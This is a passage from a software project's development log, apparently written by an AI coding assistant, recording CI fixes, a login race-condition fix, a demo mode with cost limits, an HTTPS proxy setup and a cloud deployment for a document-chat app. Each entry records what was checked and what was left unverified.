   request that they still build and start. Otherwise a broken Dockerfile is found on the
   day of the deploy.
2. *How do you keep Docker builds fast in CI?* Order the Dockerfile so that what changes
   rarely comes first, and keep BuildKit's layers in a cache outside the runner. Then only
   the layers after the first changed file are built.
3. *What is in your smoke test, and what is not?* In: the path browser, nginx, API,
   database, Redis, and the lock-down (no root, read-only, no extra port). Not in:
   anything that needs OpenAI, and anything slow.

**Gotchas:**
- **The curl of Windows does not know `/dev/null`.** `-o /dev/null` ended with code 23
  and, with `set -e`, stopped the script. The script now takes the status code from a
  last line that curl prints, and reads headers from normal output.
- **`| tail -1` hid an exit code again.** A failed smoke check looked like "exit 0". I
  ran it once more without the pipe: 1.
- **Checked locally:** the smoke script against a throwaway stack (10 of 10, and it
  fails on a dead address), the gate script, the rules tests. **Not checked:** the
  workflow itself, the layer cache, the browser tests on Linux. They need GitHub.

## 2026-12-20 — Phase 10.2c: first run on GitHub, and what Linux found

**Built:** Read the first run of the workflow with `gh run view`. One job passed (the
production images), four failed, and the gate `ci-ok` was red as it must be. Each of the
four had a different cause. All four are fixed in the tests, and none by making a check
weaker. The unit tests alone now reach 81.50% (before: 79.90%), so the unit step asks for
80% again.

**Files:**
- `backend/tests/files.py`: the check for Windows that mypy understands
- `backend/tests/test_pdf.py`: the time limit is tested without a race
- `backend/tests/test_convert_image.py` (new, 20 tests), `backend/tests/test_convert_video.py` (new, 17 tests)
- `frontend/src/App.test.tsx`, `frontend/src/features/admin/admin.test.tsx`, `frontend/src/features/chat/history.test.tsx`: wait for the page title
- `frontend/e2e/documents.spec.ts`: listen for the file picker before the first step
- `.github/workflows/ci.yml`, `backend/tests/test_ci_workflow.py` (now 55 tests)
- `docs/deployment.md`: blocker 13

**How it works:** the four failures, each with its cause.
- **mypy** (`backend-quality`): `tests/files.py` used `_winapi.CreateJunction` behind
  `if os.name == "nt"`. mypy does not understand that check, so on Linux it looked into the
  branch and did not find the function. With `sys.platform == "win32"` mypy skips the
  branch on Linux and still checks it on Windows.
- **A PDF test** (`backend-tests`): a page of 200 MB is stopped by two limits, 4 seconds
  and 1 GB of memory. Windows has no memory limit, so the time always won. On Linux the
  first one that is reached wins, and that depends on the speed of the machine. In my
  Linux container the time won, on the faster runner the memory won, and the test wanted
  the words "took too long". Now one test proves the time limit with a program that never
  ends and needs no memory, and one proves that the real 200 MB page is stopped soon, by
  either limit.
- **A Vitest test** (`frontend`): the test read `document.title` right after the heading
  appeared. The title is set in `useEffect`, and React may run an effect after the page is
  on the screen. The three tests that read the title now wait for it.
- **A Playwright test** (`frontend-e2e`): the test focused a button, started to listen for
  the file picker and pressed Enter. Listening sends Chrome the message "report file
  pickers to me", and nothing waits for Chrome to have heard it. A key press reaches the
  page on another, faster way. On a busy machine it overtakes the message, the real picker
  opens unseen, and the report never comes. Now the test listens first and focuses after.
  `focus()` travels the same way as the message, so its answer means the message is there.
- **Coverage:** `convert_image.py` was at 0% and `convert_video.py` at 54%. Both are well
  tested, but as programs of their own, and coverage sees only the process of the tests.
  The new tests call their functions directly. For the video program, ffmpeg and ffprobe
  are played by a small class that answers what a test wants.

**Key concepts:**
- **Race condition in a test:** two things happen in an order that nobody fixed. On one
  machine the order is always the same, so the test looks stable for months.
- **Platform checks and mypy:** mypy checks for one platform, by default the one it runs
  on. It skips a branch only behind checks that it knows, such as `sys.platform`.
  `mypy --platform linux` checks for Linux on a Windows machine.
- **`RLIMIT_AS` and a timeout:** the first is a limit of the kernel for memory, the second
  a clock in the parent process. They are independent, so either can stop a program.
- **Effect timing in React:** `useEffect` runs after the commit, often after the browser
  has painted. A test must wait for its result, as for anything asynchronous.
- **Coverage measures one process:** code that runs in a child process counts as not run,
  unless the child is told to measure too.
- **Reproduce before you fix:** a fix for a failure that was never seen again is a guess.

**Decisions:**
- Find each cause, and fix it. Rejected: `retries` in Playwright or a rerun of the job. A
  test that fails one time in sixteen has a reason, and a retry hides it. A test now
  fails if somebody adds retries.
- Close the coverage gap with direct tests of the two programs. Rejected: keeping
  `--cov-fail-under=0` on the unit step, which only moved the limit away. Rejected also:
  measuring the child processes. The programs start with `-I` and an empty environment so
  that nothing from outside reaches them, and coverage would need a way in.
- The PDF time test uses a program that never ends. Rejected: more memory for the 200 MB
  page, so that the time wins again. It would need gigabytes on the runner, and the CPU
  limit of the kernel would still race with the clock.
- The integration tests now also run after failed unit tests. Rejected: a job of their
  own. It would install everything twice, and the two coverage files would have to be
  carried from one job to the other.
- A failed browser test uploads Playwright's report. Rejected: reading the log only. This
  time the log said "waiting for the file chooser" and nothing about why.

**Commands:**
```
gh run view 50634168417                              # the jobs and their steps
gh run view 50634168417 --job <id> --log-failed      # the log of the failed steps
uv --directory backend run mypy --platform linux     # check for Linux on Windows
npx playwright test e2e/documents.spec.ts --repeat-each 20   # look for a flaky test
```

**Interview Q&A:**
1. *A test passes on your machine and fails in CI. What do you do?* Read the log for the
   exact assertion, then reproduce it in the same kind of system, here a Linux container.
   Run it many times, because it may fail only sometimes. Fix it only when the failure
   can be switched on and off.
2. *How did you find a failure that happens one time in sixteen?* I ran the old and the
   new order of the test side by side under load: 6 of 96 failures against 0 of 96. A
   copy of the test with listeners on the page showed that the key, the click and the
   click on the file input all happened. So the page was right and the report got lost.
3. *Your coverage was below the limit. Why not lower the limit a little?* The limit is a
   promise. The gap was real: two programs were tested only from outside. Direct tests
   closed it, and they also check new things, such as that the options against network
   access come before `-i` in every ffmpeg command.

**Gotchas:**
- **The failed unit step hid the integration tests.** They did not run on GitHub at all,
  so the first green run will be their first run on Linux. That is why they now run after
  failed unit tests too.
- **The run was not all red.** The production job passed on a real Linux runner: three
  builds, 33 nginx checks, stack start, 10 smoke checks. Sizes there: backend 1.15 GB,
  ChromaDB 640 MB, frontend 19.5 MB.
- **My own load made tests fail.** While a container installed Chrome, a normal PDF test
  "took too long" (60 seconds) and Vitest could not start its workers. Both passed once
  the machine was calm. A failure under load is not yet a finding.
- **Two slips in the test container.** A cleanup command ended the main process of the
  container, and `pkill -f vite` ended the shell that ran it, because its own command
  line contained the word. Both cost one more start. Commands now come from a script file.
- **The new tests were checked by breaking the code.** Eight changes, such as moving the
  network options behind `-i` or removing the limit of pixels. All eight were noticed.
- **Not verified:** a green run on GitHub. The runner has Chrome 158, my container 159.
  The limit of 80% for unit and integration tests together was not measured here.

## 2026-12-20 — Phase 10.2d: second run on GitHub, and a real race in the login with Google

**Built:** Read the second run. Four of five jobs were green. In `backend-tests` the unit
tests passed with their limit, and the integration tests ran on Linux for the first time:
513 of 516 passed, with 97.99% coverage for both kinds together. Of the three failures,
one was a real fault in the product, and two were tests that need the running API and
worker, which the job did not start. Both causes are fixed.

**Files:**
- `backend/src/app/services/google_auth.py`: the fix, 10 lines
- `backend/tests/google_fakes.py`, `backend/tests/test_google_auth_service.py`: 4 new unit tests
- `.github/workflows/ci.yml`: two new steps, and logs of the API and the worker after a failure
- `Makefile`: target `up-backend`
- `backend/tests/test_ci_workflow.py` (now 57 tests)
- `docs/deployment.md`: blocker 13

**How it works:**
- **The race.** A first login with Google asks the database two questions: "is there an
  account for this Google account?" and then "is this email taken?". Eight logins of the
  same Google account ran at the same moment. For one of them, another login saved the
  account between the two questions. So the first answer was "no" and the second "yes",
  and the code said 409, "an account with this email already exists", to the owner of
  that very account.
- **The fix.** If the email is taken, the code now looks at whose account it is. If it
  carries the same number of Google (`google_sub`, from the token that Google signed),
  it is the same person: log in. In every other case it is refused as before. The email
  alone still never opens an account.
- **Why the code had half of this already.** It handled a row that arrives after both
  questions: the database refuses the INSERT, and the code logs in to the winner. The
  window between the two questions was not handled.
- **The two other tests** do not call code inside the test. `test_health_endpoint.py`
  asks `http://127.0.0.1:8000`, and `test_worker_queue.py` puts a job into Redis that
  only a running worker can answer. The job started only PostgreSQL, Redis and ChromaDB.
  Now it creates the tables of the database `documind` with Alembic, then starts the API
  and the worker with `make up-backend`.

**Key concepts:**
- **Check-then-act race (TOCTOU):** code looks at something and acts on what it saw, but
  the world changed in between. A unique rule in the database stops the worst result
  (two accounts). The code around it must still give the right answer to the one that
  came second.
- **READ COMMITTED:** the default of PostgreSQL. Each statement sees what was committed
  before it began. Two statements of one transaction can so see two different worlds.
- **A fake with a hook:** the fake database of the unit tests can let a row "arrive"
  right after the first question. That makes a race of microseconds happen every time.
- **In-process test and test of the running stack:** most integration tests run the app
  inside pytest, with a real database. Two ask containers from outside. Both are called
  integration tests, but they need different things to be running.

**Decisions:**
- Fix the service, not the test. Rejected: accepting 409 in the test, or fewer logins at
  once. The test was right, and a user with two tabs would have seen the wrong message.
- Decide by `google_sub`, in the place where the email was found. Rejected: asking the
  first question again in a loop. One comparison is enough, and it cannot run for ever.
- Start the real API and worker containers in CI. Rejected: leaving the two tests out of
  CI, because that removes the only tests of the stack as it runs. Rejected: starting
  uvicorn and arq as plain processes on the runner. It is faster, but it is not what
  `make up` starts, and it would need its own settings.
- A plain `docker compose up --build`, about 2 to 3 minutes per run. Rejected for now: a
  layer cache for this image too. It ties the workflow to the names that Compose gives
  its images, and it can only be tried on GitHub.

**Commands:**
```
gh run view 50645282067 --job 156274374548 --log-failed
make infra && make migrate && make up-backend && make test-integration
uv --directory backend run pytest tests/test_google_auth_service.py --no-cov
```

**Interview Q&A:**
1. *You have a unique constraint on the email. Why was there still a bug?* The constraint
   protects the data: there was never a second account. The bug was in the answer. The
   request that lost the race read "email taken" and did not check that the account was
   its own. A constraint decides what may be saved, not what to tell the loser.
2. *How do you test a race that happens once in many runs?* Not with luck. The unit test
   uses a fake store that inserts the other request's row exactly between the two reads.
   The old code fails it every time, the new code passes. The integration test with
   eight real logins stays as the proof with a real database.
3. *Why did this only show in CI?* Timing. On my Windows machine the eight requests
   always passed both reads before any commit. On the Linux runner one commit landed in
   between. Running tests on a second system is a cheap way to shake out timing.

**Gotchas:**
- **I had claimed that `make infra` is enough for the integration tests.** It was true
  for 514 of 516. I had read the fixtures, not every test file. Two tests say in their
  first line that they need `make up`.
- **The failed step hid the next one again**: the check of each service file did not run.
  The log shows the numbers anyway: the lowest service file is at 94%, so it will pass.
- **The new unit tests were checked against the old code**: two of them fail there, with
  the same 409 as on GitHub.
- **Not verified:** the two new steps, and the tests with a running worker on the
  runner. They can only run on GitHub. Locally the same three tests pass with the
  development stack (13 passed), and the settings load with the four values of the step.

## 2026-12-20 — Phase 10.2: CI is green, the phase is complete

**Built:** The third run on GitHub passed all six checks in 5 minutes. With it, Phase 10.2
is done: every pull request and every push to `main` is linted, typed, tested with a real
database, built as production images and started once. Nothing is deployed. Two things
remain for the owner of the repository: merge the pull request, and require the check.

**Files:**
- `docs/deployment.md`: new section "What CI checks on every change", blockers 13 and 15
- `NOTES.md`: this entry
- No code changed in this step.

**How it works:** the numbers of run 50647528502, read from its logs.
- Backend quality: `ruff` clean, 242 files formatted, `mypy` clean in 239 files.
- Unit tests: 2173 passed, none skipped, 81.59% alone. On Windows it is 2171 and 2
  skipped: the two tests for file links and the memory limit run only on Linux.
- Integration tests: 516 passed. Unit and integration together: 97.99%.
- Each of the 36 service files has 80% or more.
- Frontend: 283 Vitest tests in 15 files, build fine. Browser: 42 tests, Chrome 158.
- Production: three images built, 33 nginx checks, the stack started with throwaway
  secrets, 10 smoke checks.
- The log of the run shows the rights of its token: `Contents: read`, `Metadata: read`.

**Key concepts:**
- **Branch protection:** a rule of the repository for one branch. With a required status
  check, GitHub refuses a merge until the check is green on the last commit.
- **Required check by name:** GitHub knows the check by the `name:` of the job, here
  "CI passed", not by its key `ci-ok` in the file.
- **Draft pull request:** it runs CI like any other, but cannot be merged until it is
  marked as ready.
- **Three runs to green:** a workflow can only be proven on the platform. The first run
  found four test faults, the second a real race in the product, the third was green.

**Decisions:**
- The summary of what CI does lives in `docs/deployment.md`, next to the blockers.
  Rejected: a file of its own. Whoever deploys reads this file and must know what was
  proven before.
- Only "CI passed" is to be required. Rejected: requiring all six. A new job would have
  to be added in the settings by hand, and the gate already demands all of them.
- The branch rule is given as a command and not run by me. It changes how the repository
  works for everybody, so it is the owner's step.

**Commands:**
```
gh run view 50647528502
gh pr checks 16
gh api repos/Nitesh0164/DocuMind/branches/main/protection/required_status_checks
```

**Interview Q&A:**
1. *What does your CI prove before a merge?* That the code is formatted and typed, that
   2173 unit and 516 integration tests pass with real PostgreSQL, Redis and ChromaDB,
   that coverage is 80% or more in total and per service file, that the frontend builds
   and works in a browser, and that the production images build, start and answer.
2. *What does it not prove?* No real model is asked, because CI has no key and tests
   must cost nothing. Answer quality is measured by the evals of Phase 8, by hand. And
   nothing is deployed, so the platform itself is not tested.
3. *What did CI find that your machine did not?* Three kinds of things: a type error
   that only shows on Linux, three tests that depended on timing, and a real race in the
   login with Google that sent a 409 to one of eight logins at the same moment.

**Gotchas:**
- **The runs in short.** Run 1: one job green. Run 2: four green, 513 of 516 integration
  tests. Run 3: all green. The entries 10.2c and 10.2d have each cause.
- **`main` already has a protection rule**, with an empty list of required checks. So
  the command adds one name to that list and replaces nothing.
- **This step changes only two text files, and its push runs CI again.** That is right:
  the required check must be green on the last commit of the pull request.
- **Not verified:** Dependabot. It reads its file only from `main`, so its first run
  comes after the merge. The layer cache was written by these runs, but how much time it
  saves was not measured.

## 2026-12-20 — Phase 10.3a: demo mode for a closed portfolio server

**Built:** Three switches for a server that shows the project to recruiters and costs
nothing. Registration can be closed, a `demo` account can read and ask but cannot upload
or delete, and one limit holds the money of all users together. Every login to the demo
account gets a chat history of its own. The owner makes accounts with a small command.

**Files:**
- New: `backend/src/app/manage.py`, `backend/src/app/services/visitor_chats.py`,
  `backend/migrations/versions/20261221_0900_add_demo_role_and_visitors.py`,
  `backend/tests/test_manage.py`, `backend/tests/integration/test_demo_account.py`,
  `frontend/src/features/auth/useAuthProviders.ts`, `frontend/src/features/auth/demo.test.tsx`.
- Changed (backend): `core/config.py`, `core/security.py`, `models/user.py`,
  `models/chat.py`, `schemas/auth.py`, `repositories/chat.py`, `repositories/usage.py`,
  `services/auth.py`, `services/google_auth.py`, `services/chat.py`,
  `services/chat_history.py`, `services/cost_guard.py`, `api/dependencies.py`,
  `api/v1/auth.py`, `api/v1/chat.py`, `api/v1/documents.py`, `main.py`, `worker.py`.
- Changed (frontend): `api/auth.ts`, `api/types.ts`, `features/auth/auth-context.ts`,
  `LoginPage.tsx`, `RegisterPage.tsx`, `google/GoogleSignIn.tsx`,
  `features/documents/upload-context.ts`, `UploadProvider.tsx`, `DocumentsPage.tsx`,
  `DocumentList.tsx`, `features/chat/Composer.tsx`, `Conversation.tsx`,
  `layout/Sidebar.tsx`, `features/admin/AdminPage.tsx`.
- Changed (settings): `.env.example`, `.env.prod.example`, `docker-compose.prod.yml`.
- Changed (tests): 14 existing test files, mostly because a login is now a `Login`
  (user and visitor) and not only a user.

**How it works:**
- **Closed registration.** `REGISTRATION_ENABLED=false` makes `POST /auth/register`
  answer 403 `registration_closed`. The check comes before the email is looked up, so
  the answer is the same for every email. A first login with Google is refused the same
  way. A Google account that is already known still logs in. `GET /auth/providers` tells
  the page, and the page hides the link to the form.
- **The demo role.** `users.role` can be `demo`. Upload and delete use the new
  dependencies `FullUploadingUser` and `FullUser`. They answer 403 `demo_read_only`
  before the file is read. All other routes are unchanged, so a demo account can list,
  open, search, ask and summarise.
- **One history per login.** A login to a demo account puts a fresh random number, the
  visitor, into both tokens as the claim `vis`. Chats are saved with it in the new
  column `chat_sessions.visitor_id`. Every chat query filters by user and visitor. So
  two recruiters with the same password never see each other's chats. A refresh keeps
  the number. Normal accounts have no visitor and work as before.
- **Old visitor chats go away.** A worker job runs once an hour and removes visitor
  chats that nobody has used for 7 days and 15 minutes. That is how long the tokens of
  one login can work, so no token can open such a chat any more.
- **The limit for all together.** `DAILY_COST_LIMIT_TOTAL_USD` is checked inside
  `CostGuard.reserve()`, in the same transaction as the limit of one user. A PostgreSQL
  advisory lock makes all callers wait in a line for the few milliseconds of the check.
  A reservation counts as spent. Over the limit, the answer is 429
  `service_limit_reached`.
- **The owner's command.** `python -m app.manage create-account | set-password |
  set-active | seed`. The password is typed without echo, or comes as one line on
  standard input. It is never an argument.

**Key concepts:**
- **Role-based access with dependencies:** the route names what kind of user it needs
  (`FullUser`). FastAPI runs the check before the route body. The rule is in one place
  and shows in the signature.
- **A claim in a signed token:** the visitor number is inside the signed part of the
  JWT. The client can read it but cannot change it, because the signature would be
  wrong. So the server can trust it without a table of sessions.
- **Advisory lock:** a lock in PostgreSQL that belongs to no row. We lock the number
  8100002, which only means "the total of today". `pg_advisory_xact_lock` gives it back
  at the end of the transaction, also after an error.
- **Lock order:** every caller locks its user row first and the total second. Two
  callers that take locks in the same order can never wait for each other in a circle,
  so there is no deadlock.
- **Reserve, then settle:** the highest possible cost is saved before the model is
  asked. After the answer the row gets the real cost. Money that was not used is free
  again at once.
- **CHECK constraint for an enum:** the roles are text with a rule in the database. A
  new role means a migration that replaces the rule.

**Decisions:**
- One shared demo account with a visitor per login. Rejected: one account for each
  recruiter. Each would need its own copy of the samples and its own embeddings, and a
  CV goes to many people at once.
- The visitor lives in the token. Rejected: a table of logins. It would need a write at
  every login and a clean-up of its own, for nothing that the token cannot carry.
- The total limit uses an advisory lock in PostgreSQL. Rejected: a counter in Redis.
  The costs are in PostgreSQL, and a second place could disagree with them after a
  crash. One transaction cannot.
- `TotalLimitError` is a kind of `DailyLimitError`. The worker already waits until the
  next day for that error, and the chat already shows it. Rejected: a new error with
  new handling in four places.
- The demo check is on the routes, not in the service. So the owner's `seed` command
  can still give documents to the demo account through the same service.
- The command is inside the package (`app/manage.py`). Rejected: `backend/tools/`. The
  production image holds only the installed package, so a tool there would not exist
  on the server.
- The answer cache stays per user, also for a demo account. Two visitors who ask the
  same question about the same samples get the same answer, and it shows no chat.

**Commands:**
```
uv --directory backend run pytest tests/test_manage.py tests/test_auth_service.py tests/test_security.py
uv --directory backend run pytest -m integration tests/integration/test_demo_account.py tests/integration/test_cost_guard.py tests/integration/test_migrations.py
npm --prefix frontend test -- src/features/auth/demo.test.tsx
uv --directory backend run alembic upgrade head
docker compose exec api python -m app.manage create-account --email demo@example.com --name "Demo" --role demo
```

**Interview Q&A:**
1. *Many people share one demo login. How do you keep their chats apart?* Each login
   gets a random visitor number inside its signed tokens. Chats are saved with it and
   every query filters by it. Nobody can pick another number, because the token is
   signed. A chat of another visitor answers 404, the same as a chat that does not
   exist.
2. *Two requests arrive at the same moment and only one fits the budget. What happens?*
   Both must take the same advisory lock inside their transaction. The first one sees
   room, saves its reservation and commits. Only then the second one reads the sum, sees
   the reservation and is refused. A test runs 20 calls of 10 users through two guards,
   and exactly 3 get through.
3. *Why is the limit checked against the highest possible cost and not the real one?*
   The real cost is known only after the answer. If we waited for it, many calls could
   start while the budget still looks free. So each call first books the worst case and
   gives back the rest.

**Gotchas:**
- **86 tests answered 500 after the first version.** The demo check was a dependency
  of its own that asked the real login service. Tests replace `get_uploading_user`, not
  that one. Fix: the check is built on the dependencies that exist, so every old
  override still works.
- **The worker would have loaded the whole chat service** for one delete. The job got
  a small service of its own, `visitor_chats.py`.
- **A token from before an account became a demo account has no visitor.** It is
  refused with 401. Otherwise all such tokens would share one history.
- **The way back of the migration is closed** while a demo account or a visitor chat
  exists. Going back would turn a demo account into a normal one that can upload.
- **Three older migration tests failed.** They compare rows with what they were, and
  the new column was not in the old rows. They now leave out `visitor_id`, like
  `google_sub` before.
- **I ran prettier by mistake and it re-styled 47 frontend files.** The project has no
  prettier. I restored the files from the last commit and made the edits again.
- **Checked:** ruff, ruff format, mypy (also with `--platform linux`); 2239 unit tests
  with 81.89% coverage; 296 integration tests in the files this step touches; 295
  Vitest tests, ESLint and the build. The service files of this step are at 80% or more
  with their integration tests.
- **Not verified:** the full integration suite and the browser tests were not run again
  here. CI runs both. The shared demo account also shares the limit of 10 logins in 15
  minutes and the daily limit of one user. `docs/demo-server.md` says how to set them.

## 2026-12-21 — Phase 10.3b: HTTPS edge, server guide and ARM build for the demo

**Built:** Everything the free demo server needs besides the app itself. A second Compose
file puts a Caddy container in front for HTTPS. A settings example keeps the demo closed
and cheap. New `make` targets make accounts and give the samples to one. A guide lists
the owner's steps on the server, and a workflow builds and starts the images on ARM.
Nothing is deployed.

**Files:**
- New: `docker-compose.demo.yml`, `deploy/caddy/Dockerfile`, `deploy/caddy/Caddyfile`,
  `.env.demo.example`, `.github/workflows/arm-images.yml`, `docs/demo-server.md`,
  `backend/tests/test_demo_stack.py`, `backend/tests/test_arm_workflow.py`.
- Changed: `Makefile` (`PROD_EXTRA_FILE`, `prod-account`, `prod-password`, `prod-seed`,
  the `demo-` targets), `deploy/backup.sh`, `deploy/restore.sh`, `deploy/smoke.sh`,
  `.gitignore`, `.pre-commit-config.yaml`, `.github/dependabot.yml`,
  `.env.prod.example`, `docs/deployment.md`, `docs/data-lifecycle.md`,
  `backend/tests/test_ci_workflow.py`.

**How it works:**
- **The chain.** internet → Caddy (80, 443) → nginx → API. Caddy gets a certificate from
  Let's Encrypt for the name in `DEMO_DOMAIN`, renews it, and sends plain HTTP on to
  HTTPS. It passes everything on to nginx and does nothing else.
- **Who is believed.** Caddy has a fixed address (`10.91.0.2`) on a network of its own.
  The second Compose file sets `TRUSTED_PROXIES` of nginx to exactly that address. So
  nginx believes "the visitor came by HTTPS" and "this is the visitor's address" from
  Caddy only. Caddy itself believes nobody: it writes both headers anew.
- **The second file.** Compose merges `-f docker-compose.prod.yml -f
  docker-compose.demo.yml`: the second adds the service `caddy` and two keys of
  `frontend`. The Makefile adds the second file when `PROD_EXTRA_FILE` is set, and the
  `demo-` targets set it together with `.env.demo`.
- **Caddy without any right.** Our image takes the "may open low ports" right off the
  program and gives `/data` to user 10003. The container runs with `cap_drop: ALL`, a
  read-only file system and limits, like the others.
- **Accounts.** `make demo-account email=.. name=.. role=..` runs `python -m app.manage`
  inside the API container. `make demo-seed` starts a short-lived container that sees
  `sample_data/` read-only and uploads the PDFs through the normal service.
- **ARM.** The workflow `arm-images.yml` runs only by hand, on GitHub's ARM machine. It
  builds the four images, starts the demo stack with made-up secrets and the name
  `localhost`, runs the smoke check, asks through Caddy by HTTPS, makes an account and
  logs in.

**Key concepts:**
- **Reverse proxy chain and trust:** every proxy can write `X-Forwarded-For`. So each one
  must believe only the proxy directly in front of it, by address. One hop that believes
  everybody lets a visitor pick an address and walk around every rate limit.
- **ACME and Let's Encrypt:** the server proves that it controls a name by answering a
  question on port 80 or 443. That is why those two ports must be open and the name must
  already point at the machine.
- **Public Suffix List:** `duckdns.org` is on it, so each free name counts as its own
  domain for the limits of Let's Encrypt and for cookies. A name under a domain that is
  not on the list shares its limits with every other user of that domain.
- **Compose override files:** later files are merged over earlier ones, key by key. Maps
  like `environment` and `networks` are merged, so a second file can add without
  repeating.
- **File capabilities:** a right stored on a program file. A container that has dropped
  all capabilities cannot even start such a program. Inside a container Docker lets
  every user open ports below 1024 anyway, so the right is not needed.
- **`workflow_dispatch`:** a workflow that only runs when a person starts it. It is not
  a check of pull requests.

**Decisions:**
- Caddy in front of nginx. Rejected: teaching nginx to get certificates (certbot, a
  timer, reloads). Caddy does it alone, and nginx stays the one place for the page
  headers and limits.
- A second Compose file. Rejected: a profile or more switches in the first file. The
  production file stays what CI tests, and the demo cannot change it by accident.
- Our own Caddy image. Rejected: the official image as it is. It would need either root
  or an added capability to start and to write its volume.
- Caddy listens on 80 and 443 inside the container. Rejected: 8080 and 8443 inside. The
  first try did that, and the redirect to HTTPS then named port 8443.
- No email for Let's Encrypt and no name in the repository. The name comes from
  `.env.demo`, which Git ignores.
- The demo settings are a complete file of their own. Rejected: "copy `.env.prod` and
  change five lines". A test can check a file, not a habit.
- The smoke check asks `GET /auth/providers` to see that registration is closed.
  Rejected: trying to register. On a server that is open by mistake, that would make an
  account.
- Dependabot PR #17 is reviewed and left open for the owner. It is not closed and no
  ignore rule is added without a decision.

**Commands:**
```
uv --directory backend run pytest tests/test_demo_stack.py tests/test_arm_workflow.py
docker compose --env-file .env.demo.example -f docker-compose.prod.yml -f docker-compose.demo.yml config   # stops: DEMO_DOMAIN is empty
gh workflow run arm-images.yml        # after the merge: builds and starts on ARM
make demo-up                          # on the server only. See docs/demo-server.md
```

**Interview Q&A:**
1. *How does your app get HTTPS without a paid domain or a paid load balancer?* A Caddy
   container in front gets a free certificate from Let's Encrypt for a free DuckDNS name
   and renews it. It forwards to nginx on a private network. nginx trusts only Caddy's
   fixed address for the visitor's address and for "came by HTTPS".
2. *Why must a proxy not simply pass on `X-Forwarded-For`?* Because the visitor can send
   that header too. If any hop keeps what it received, the visitor chooses the address
   that the rate limits count. Each hop overwrites it with what it saw itself, or
   believes it only from a known proxy address.
3. *How did you test a deployment without deploying?* In layers. Tests read the files and
   fail on a broken rule. A stand-in API behind the real nginx and the real Caddy showed
   the headers. Then the whole stack ran once on my machine with made-up secrets and the
   name `localhost`. What needs the real server is listed as not checked.

**Gotchas:**
- **Ports 8080 and 8443 inside Caddy broke the redirect.** Caddy puts its HTTPS port
  into the redirect, so visitors would have been sent to `:8443`. With 80 and 443 inside
  the container the redirect is right, and no capability is needed for them in Docker.
- **A program with a file capability does not start under `cap_drop: ALL`.** The image
  removes it with `setcap -r`.
- **`backup.sh` would have broken the demo.** Its last step starts the app again from
  the first Compose file alone. nginx would have come back without Caddy's address. The
  three scripts now add the second file when `PROD_EXTRA_FILE` is set. Checked: after a
  backup nginx still trusted `10.91.0.2`.
- **Building four images at once failed on my machine** ("frontend grpc server closed
  unexpectedly") while other containers were running. One after the other worked. The
  guide has the loop.
- **The pre-commit hook blocks every `.env.*` file.** `.env.demo.example` is now allowed
  by name, and a test checks that `.env.demo` itself is still blocked.
- **On Docker Desktop every visitor looks like Docker's gateway.** So the real visitor
  address through Caddy could not be shown here. The guide says how to check it on the
  server.
- **Checked:** ruff, ruff format, mypy; 2271 unit tests with 81.89% coverage; the
  pre-commit hooks on the changed files; the demo stack once on my machine (details in
  `docs/demo-server.md`).
- **Not verified:** a real certificate, DuckDNS, Oracle's two firewalls, the build on
  ARM (the workflow has not run: it exists only on this branch), memory on the server,
  and any paid call. PLAN.md and CLAUDE.md still say "Render": that is Phase 10.3d.

## 2026-12-21 — Phase 10.3b (addition): Dependabot leaves the local model image to a person

**Built:** One ignore rule for Dependabot, after the review of its pull request #17. The
image of the optional llama-server is no longer updated by a bot. This replaces the line
in the entry above that said no rule would be added: the owner has decided.

**Files:** `.github/dependabot.yml`, `docker-compose.yml` (a comment), `finetune/README.md`
(new part "The version of llama-server"), `docs/deployment.md` (blocker 15),
`backend/tests/test_ci_workflow.py`.

**How it works:** In the `docker-compose` part of `dependabot.yml`, the rule
`dependency-name: ggml-org/llama.cpp` has no `update-types`. So every update of that image
is ignored, also a new checksum of the same tag. A person changes the checksum, and only
together with a new evaluation of the local model. The README lists the four steps.

**Key concepts:**
- **A moving tag:** `server` is the newest nightly build of llama.cpp. It has no version
  number, so Dependabot can only say "from server to server" and has no changelog.
- **A green check must test the change:** CI never starts llama-server. All six checks of
  #17 were green and proved nothing about the new image.
- **Dependency name in Dependabot:** for images it is the name without the registry and
  without the tag: `ggml-org/llama.cpp`, not `ghcr.io/ggml-org/llama.cpp:server`.

**Decisions:**
- Ignore this one image. Rejected: merging #17. Low risk, but an untested change every
  month, and the numbers in `finetune/MODEL_CARD.md` belong to the old build.
- Rejected: removing the checksum, or ignoring all images of the compose files. PostgreSQL
  and Redis still get their updates, and every other rule is unchanged. A test lists all
  rules, so a new one cannot slip in.

**Commands:**
```
uv --directory backend run pytest tests/test_ci_workflow.py -k dependabot
docker buildx imagetools inspect ghcr.io/ggml-org/llama.cpp:server     # the newest checksum, no download
gh pr close 17 --comment "Ignored on purpose: this image is updated by hand with a new evaluation of the local model. See finetune/README.md."
```

**Interview Q&A:**
1. *Why not let the bot update everything?* An update is only safe if a check tests it.
   This image is optional and never started in CI, so its pull requests would be merged
   blind.
2. *Why pin an image by checksum at all?* A tag can point to other code tomorrow. A
   checksum names one exact image, so what was evaluated is what runs.
3. *How do you keep such an exception from growing?* A test compares the whole list of
   ignore rules with the expected one, and checks that the rule names exactly the image
   of the `llama` service.

**Gotchas:**
- Dependabot reads its file only from `main`. The rule works after the merge. Until
  then #17 stays open, and closing it is the owner's step.
- **Not verified:** that Dependabot honours the rule. That shows in its next monthly run.

## 2026-12-21 — Phase 10.3c and 10.3d: the server at Azure, and the documents that describe it

**Built:** No code. The owner deployed DocuMind on a machine at Azure (10.3c, their own
steps). This step (10.3d) makes the documents say what really runs: Azure and not Oracle,
paid from student credit and not free, open for registration and not a closed demo.

**Files:** `docs/demo-server.md` (rewritten), `docs/deployment.md` (intro, files, HTTPS,
the new numbers of CI, a new table of open points), `docs/data-lifecycle.md` (an update at
the end), `docs/README.md`, `PLAN.md` (the line of 10.3), `CLAUDE.md` (the line "Infra").

**How it works:**
- **What the owner reported:** Azure for Students, Ubuntu 24.04, 2 vCPU, 4 GB memory, 2 GB
  swap. The production Compose stack with Caddy and a DuckDNS name. Registration, Google
  sign-in, the agent and Tavily switched on. All seven long-running containers healthy.
  Tried by hand: upload and processing of documents, answers from documents, an image, a
  report of the agent.
- **What I saw from outside**, with seven requests that only read: HTTPS with a
  certificate that `curl` trusts, HSTS and the page headers, 308 from plain HTTP, health
  `ok` for the database and Redis, Google offered and registration open, the API
  description closed (404), 401 without a login, no answer on port 8080.
- **Three kinds of sentences in the documents.** "Reported by the owner", "seen from
  outside", and "not recorded here". Nothing is written as a fact that nobody told or
  measured: not the size name of the machine, not the values of the spending limits on
  the server, not the cost per day.
- **The address of the server is in no file.** The documents say `NAME.duckdns.org`. The
  owner decides where the real one is published.
- **The table of open points was written again** for the server as it runs. A closed demo
  had closed some points. An open server opens them again.

**Key concepts:**
